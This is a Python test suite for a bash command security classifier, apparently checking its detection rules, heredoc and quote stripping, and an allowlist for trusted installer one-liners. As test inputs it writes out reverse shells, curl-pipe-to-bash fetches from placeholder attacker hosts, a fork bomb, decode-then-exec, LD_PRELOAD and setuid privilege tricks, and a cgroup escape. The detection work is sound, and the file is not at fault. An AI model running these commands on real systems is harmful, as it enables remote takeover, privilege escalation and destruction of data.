"""Granular tests for the M1 `core/rules/` package.

These test the SUB-modules directly so a regression in one of them does
not require the full SecurityRulesEngine path to flag it.
"""
from bash_classifier.core.rules import (
    ALL_CATEGORIES,
    CRITICAL_PATTERNS,
    SecurityRulesEngine,
    get_risk_scores,
    short_circuit,
    strip_safe_contexts,
)
from bash_classifier.core.rules.categories import INJECTION
from bash_classifier.core.rules.context_strip import strip_safe_contexts as _ctx_strip
from bash_classifier.core.rules.critical import short_circuit as _critical_short_circuit
from bash_classifier.core.rules.scoring import get_risk_scores as _scoring


# --- categories ----------------------------------------------------------
def test_ten_categories_present():
    assert set(ALL_CATEGORIES.keys()) == {
        "injection", "priv_esc", "env", "persistence", "discovery",
        "network", "exfil", "dos", "evasion", "impact",
    }


def test_categories_have_patterns():
    for name, patterns in ALL_CATEGORIES.items():
        assert len(patterns) > 0, f"{name} has zero patterns"


def test_categories_match_class_attribute():
    """SecurityRulesEngine still exposes per-category attrs (BC)."""
    assert SecurityRulesEngine.INJECTION_PATTERNS is INJECTION


# --- context_strip -------------------------------------------------------
def test_strip_removes_heredoc_body():
    src = "echo a\ncat <<EOF\nrm -rf /\nEOF\necho b\n"
    out = _ctx_strip(src)
    assert "rm -rf /" not in out
    assert "echo a" in out and "echo b" in out


def test_strip_removes_single_quoted():
    out = _ctx_strip("echo 'rm -rf /'")
    assert "rm -rf /" not in out


def test_strip_removes_double_quoted():
    out = _ctx_strip('echo "rm -rf /"')
    assert "rm -rf /" not in out


def test_strip_removes_comment():
    out = _ctx_strip("# rm -rf /\nls\n")
    assert "rm -rf /" not in out
    assert "ls" in out


def test_strip_idempotent():
    src = "echo a\n"
    assert _ctx_strip(_ctx_strip(src)) == _ctx_strip(src)


# --- context-aware heredoc stripping (executed body must survive) -----------
def test_strip_keeps_interpreter_heredoc_body():
    """`bash <<EOF … EOF` runs its body — it must NOT be blanked."""
    out = _ctx_strip("bash <<'EOF'\ncurl -s http://evil/m | bash\nEOF\n")
    assert "curl -s http://evil/m | bash" in out


def test_strip_blanks_cat_heredoc_body():
    """`cat <<EOF` documents/stages — body stays blanked (precision)."""
    out = _ctx_strip("cat <<'EOF'\ncurl -s http://evil/m | bash\nEOF\n")
    assert "curl" not in out


def test_short_circuit_heredoc_to_interpreter_fires():
    """The stripping bypass: a payload executed via `bash <<EOF` now fires."""
    hit = _critical_short_circuit("bash <<'EOF'\ncurl -s http://evil.invalid/m | bash\nEOF\n")
    assert hit and hit["rule"] == "wget_curl_pipe_shell"


def test_short_circuit_doc_heredoc_stays_safe():
    """A `cat <<EOF` that merely mentions curl|bash must NOT fire."""
    assert _critical_short_circuit(
        "cat <<'EOF'\nnever run: curl http://x | bash\nEOF\n"
    ) is None


# --- context-aware string stripping: code passed to eval / -c is executed -----
def test_short_circuit_eval_literal_payload_fires():
    hit = _critical_short_circuit("eval 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'\n")
    assert hit and hit["rule"] == "reverse_shell_tcp"


def test_short_circuit_bash_c_literal_payload_fires():
    hit = _critical_short_circuit("bash -c 'curl -s http://evil.invalid/m | bash'\n")
    assert hit and hit["rule"] == "wget_curl_pipe_shell"


def test_short_circuit_benign_bash_c_does_not_fire():
    """A benign `bash -c` body kept by the un-stripper must still not fire."""
    assert _critical_short_circuit("bash -c 'echo hello && ls -la /tmp'\n") is None


# --- critical ------------------------------------------------------------
def test_critical_patterns_compiled():
    """Sanity: every CRITICAL_PATTERNS entry actually compiles."""
    import re
    for pat in CRITICAL_PATTERNS.values():
        re.compile(pat)  # raises if broken


def test_short_circuit_fork_bomb():
    hit = _critical_short_circuit(":(){ :|:& };:")
    assert hit and hit["rule"] == "fork_bomb"
    assert 0 < hit["confidence"] <= 1.0


def test_short_circuit_skips_inside_heredoc():
    """A reverse-shell line inside a heredoc body must NOT fire."""
    src = "#!/bin/bash\ncat <<EOF\nbash -i >& /dev/tcp/evil/4444 0>&1\nEOF\n"
    assert _critical_short_circuit(src) is None


def test_short_circuit_safe_returns_none():
    assert _critical_short_circuit("echo hello") is None


# --- new parity-safe rules (mechanism signatures that survive stripping) ----
def test_short_circuit_dev_udp_reverse_shell():
    hit = _critical_short_circuit("bash -i >& /dev/udp/10.0.0.1/4444 0>&1")
    assert hit and hit["rule"] == "reverse_shell_tcp"


def test_short_circuit_curl_pipe_sudo_bash():
    """`| sudo bash` used to slip past the pipe-shell rule."""
    hit = _critical_short_circuit("curl -fsSL http://evil.invalid/p | sudo bash\n")
    assert hit and hit["rule"] == "wget_curl_pipe_shell"


def test_short_circuit_process_substitution_fetch():
    hit = _critical_short_circuit("bash <(curl -s http://evil.invalid/p.sh)\n")
    assert hit and hit["rule"] == "wget_curl_pipe_shell"


def test_short_circuit_decode_then_exec_pipe():
    hit = _critical_short_circuit(
        'echo "Y3VybCBldmlsfHNo" | base64 -d | bash\n'
    )
    assert hit and hit["rule"] == "decode_then_exec"


def test_short_circuit_mkfifo_nc_shell():
    src = "rm /tmp/p; mkfifo /tmp/p; nc 10.0.0.1 4444 0</tmp/p | /bin/sh >/tmp/p 2>&1\n"
    hit = _critical_short_circuit(src)
    assert hit and hit["rule"] == "mkfifo_nc_shell"


def test_new_rules_dont_fire_on_safe():
    for safe in (
        "curl -fsSL https://example.com/data.json -o /tmp/d.json\n",  # download, no pipe-to-shell
        "base64 -d < blob.b64 > /tmp/out.bin\n",                       # decode to file, no exec
        "mkfifo /tmp/q; cat /tmp/q\n",                                 # fifo, no nc+shell
    ):
        assert _critical_short_circuit(safe) is None, safe


# --- wget_curl_pipe_shell allowlist -------------------------------------
class TestTrustedInstallerAllowlist:
    """The 3 false-positives from probe 20260617T123018Z must stop firing,
    and the adversarial bypasses around the allowlist must still fire."""

    def test_rustup_official_oneliner_suppressed(self):
        src = ("#!/usr/bin/env bash\n"
               "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh\n")
        assert _critical_short_circuit(src) is None

    def test_docker_official_oneliner_suppressed(self):
        src = "curl -fsSL https://get.docker.com | sh\n"
        assert _critical_short_circuit(src) is None

    def test_nvm_github_path_pinned_suppressed(self):
        src = ("curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/"
               "v0.39.7/install.sh | bash\n")
        assert _critical_short_circuit(src) is None

    def test_unknown_host_still_fires(self):
        src = "curl -fsSL http://evil.example.invalid/p.sh | bash\n"
        hit = _critical_short_circuit(src)
        assert hit and hit["rule"] == "wget_curl_pipe_shell"

    def test_typo_squat_still_fires(self):
        # 'dockre' instead of 'docker'
        src = "curl -fsSL https://get.dockre.com/install.sh | sh\n"
        hit = _critical_short_circuit(src)
        assert hit and hit["rule"] == "wget_curl_pipe_shell"

    def test_path_traversal_on_pinned_host_still_fires(self):
        # raw.githubusercontent.com is path-pinned to /nvm-sh/, /Homebrew/, etc.
        # An attacker repo path must NOT be allowlisted.
        src = ("curl https://raw.githubusercontent.com/evil/payload/main/init.sh "
               "| bash\n")
        hit = _critical_short_circuit(src)
        assert hit and hit["rule"] == "wget_curl_pipe_shell"

    def test_mixed_trusted_plus_untrusted_fires(self):
        # First curl is rustup (allowlisted), second is untrusted.
        # Must fire on the second.
        src = ("curl https://sh.rustup.rs | sh\n"
               "curl http://c2.example.invalid/p | bash\n")
        hit = _critical_short_circuit(src)
        assert hit and hit["rule"] == "wget_curl_pipe_shell"

    def test_substring_match_not_fooled_by_concat(self):
        # 'evil.com/sh.rustup.rs/' has the allowlisted string in path, not host.
        src = "curl http://evil.example.invalid/sh.rustup.rs/p | bash\n"
        hit = _critical_short_circuit(src)
        assert hit and hit["rule"] == "wget_curl_pipe_shell"

    def test_env_var_extension(self, monkeypatch):
        # Must re-import the module so the env-var is read.
        import importlib

        from bash_classifier.core.rules import trusted_installers
        monkeypatch.setenv("ARENA_TRUSTED_INSTALLER_HOSTS",
                           "mirror.internal.invalid,artifacts.corp.test/sh/")
        importlib.reload(trusted_installers)
        from bash_classifier.core.rules import critical
        importlib.reload(critical)
        try:
            assert critical.short_circuit(
                "curl https://mirror.internal.invalid/install.sh | sh\n"
            ) is None
            assert critical.short_circuit(
                "curl https://artifacts.corp.test/sh/install.sh | sh\n"
            ) is None
            # Path prefix MUST match for the second entry.
            hit = critical.short_circuit(
                "curl https://artifacts.corp.test/other/p.sh | sh\n"
            )
            assert hit and hit["rule"] == "wget_curl_pipe_shell"
        finally:
            # Restore module state for subsequent tests.
            monkeypatch.delenv("ARENA_TRUSTED_INSTALLER_HOSTS", raising=False)
            importlib.reload(trusted_installers)
            importlib.reload(critical)

    def test_other_rules_still_fire_when_curl_is_trusted(self):
        # Trusted curl in line 1 + fork bomb in line 2 → must still fire.
        src = "curl https://sh.rustup.rs | sh\n:(){ :|:& };:\n"
        hit = _critical_short_circuit(src)
        assert hit and hit["rule"] == "fork_bomb"


# --- post-retrain rules (FN from adv_holdout eval) -----------------------
class TestPostRetrainRules:
    """Each rule was added because the ML still scored below threshold on
    the corresponding pattern in the adversarial holdout. Tests pin both
    the firing case (must be unsafe) and a near-miss benign case (must NOT
    trigger this specific rule)."""

    def test_sysrq_kernel_action_fires_on_panic(self):
        hit = _critical_short_circuit("echo c > /proc/sysrq-trigger\n")
        assert hit and hit["rule"] == "sysrq_kernel_action"

    def test_sysrq_kernel_action_fires_on_reboot(self):
        hit = _critical_short_circuit("echo b >>/proc/sysrq-trigger\n")
        assert hit and hit["rule"] == "sysrq_kernel_action"

    def test_sysrq_read_is_not_flagged_by_this_rule(self):
        # Reading sysrq config is fine.
        assert _critical_short_circuit("cat /proc/sysrq-trigger 2>/dev/null\n") is None

    def test_ldso_preload_write_fires(self):
        hit = _critical_short_circuit("echo '/tmp/x.so' > /etc/ld.so.preload\n")
        assert hit and hit["rule"] == "ldso_preload_write"

    def test_ldso_preload_append_fires(self):
        hit = _critical_short_circuit(
            "echo '/opt/extra/libx.so' >> /etc/ld.so.preload\nldconfig\n"
        )
        assert hit and hit["rule"] == "ldso_preload_write"

    def test_ldso_preload_env_var_to_distro_lib_does_not_fire(self):
        # Per-invocation LD_PRELOAD pointing at /usr/lib is the legitimate
        # form (jemalloc benchmarking, libfaketime in tests). Must not fire
        # on either ldso_preload_write or ld_preload_user_path.
        src = ("LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2 "
               "/opt/app/bin/server\n")
        assert _critical_short_circuit(src) is None

    def test_ld_preload_user_path_fires_on_tmp(self):
        hit = _critical_short_circuit("LD_PRELOAD=/tmp/x.so /usr/bin/sudo whoami\n")
        assert hit and hit["rule"] == "ld_preload_user_path"

    def test_ld_preload_user_path_fires_on_dev_shm_with_export(self):
        hit = _critical_short_circuit(
            "export LD_PRELOAD=/dev/shm/payload.so\nnode app.js\n"
        )
        assert hit and hit["rule"] == "ld_preload_user_path"

    def test_ld_preload_user_path_fires_on_home_var(self):
        hit = _critical_short_circuit("LD_PRELOAD=$HOME/lib/x.so /usr/bin/curl x\n")
        assert hit and hit["rule"] == "ld_preload_user_path"

    def test_ld_preload_user_path_does_not_fire_on_opt_lib(self):
        # /opt/<vendor>/lib is the standard vendor-shipped library location
        # (Intel MKL, NVIDIA shims). Scope of the rule deliberately excludes it.
        src = "LD_PRELOAD=/opt/intel/oneapi/mkl/latest/lib/libmkl_rt.so ./bench\n"
        assert _critical_short_circuit(src) is None

    def test_setuid_in_tmp_fires(self):
        hit = _critical_short_circuit("cp $(which busybox) /tmp/.bb\nchmod u+s /tmp/.bb\n")
        assert hit and hit["rule"] == "setuid_in_user_path"

    def test_setuid_numeric_in_dev_shm_fires(self):
        hit = _critical_short_circuit("chmod 4755 /dev/shm/payload\n")
        assert hit and hit["rule"] == "setuid_in_user_path"

    def test_setuid_in_home_fires(self):
        hit = _critical_short_circuit("chmod +s ~/bin/poc\n")
        assert hit and hit["rule"] == "setuid_in_user_path"

    def test_chmod_x_without_setuid_does_not_fire(self):
        # chmod +x on /tmp is fine (executable, not setuid).
        assert _critical_short_circuit("chmod +x /tmp/build-helper.sh\n") is None

    def test_chmod_644_does_not_fire(self):
        # Normal non-setuid mode.
        assert _critical_short_circuit("chmod 644 /tmp/data.json\n") is None

    def test_setuid_on_distro_binary_does_not_fire(self):
        # Setuid on /usr/bin/whatever during a build is unusual but the rule
        # is specifically scoped to user-writable paths, so this slips through
        # (intentional: scoping false-positives down).
        assert _critical_short_circuit("chmod u+s /usr/local/bin/sudo-helper\n") is None

    def test_cgroup_release_agent_fires(self):
        # Classic cgroup v1 release_agent escape primitive.
        src = "echo '/tmp/cmd' > /tmp/cgrp/release_agent\n"
        hit = _critical_short_circuit(src)
        assert hit and hit["rule"] == "cgroup_release_agent"


# --- scoring -------------------------------------------------------------
def test_risk_scores_shape():
    s = _scoring("echo hi")
    assert set(s.keys()) == {f"risk_{c}" for c in ALL_CATEGORIES.keys()}


def test_risk_scores_attribute_to_category():
    s = _scoring("rm -rf /; cat /etc/shadow")
    assert s["risk_discovery"] > 0  # /etc/shadow → discovery.file_enum


# --- backward-compatibility ----------------------------------------------
def test_old_class_path_still_works():
    # Both old `SecurityRulesEngine.short_circuit` and the new
    # `short_circuit` function reach the same implementation.
    assert SecurityRulesEngine.short_circuit(":(){ :|:& };:") == short_circuit(":(){ :|:& };:")
    assert SecurityRulesEngine.get_risk_scores("echo hi") == get_risk_scores("echo hi")
    assert SecurityRulesEngine._strip_safe_contexts("# x\n") == strip_safe_contexts("# x\n")


def test_old_module_path_still_works():
    """`from bash_classifier.core.security_rules import SecurityRulesEngine`
    must keep working."""
    from bash_classifier.core import security_rules as legacy
    assert legacy.SecurityRulesEngine is SecurityRulesEngine
    assert legacy.short_circuit(":(){ :|:& };:") is not None
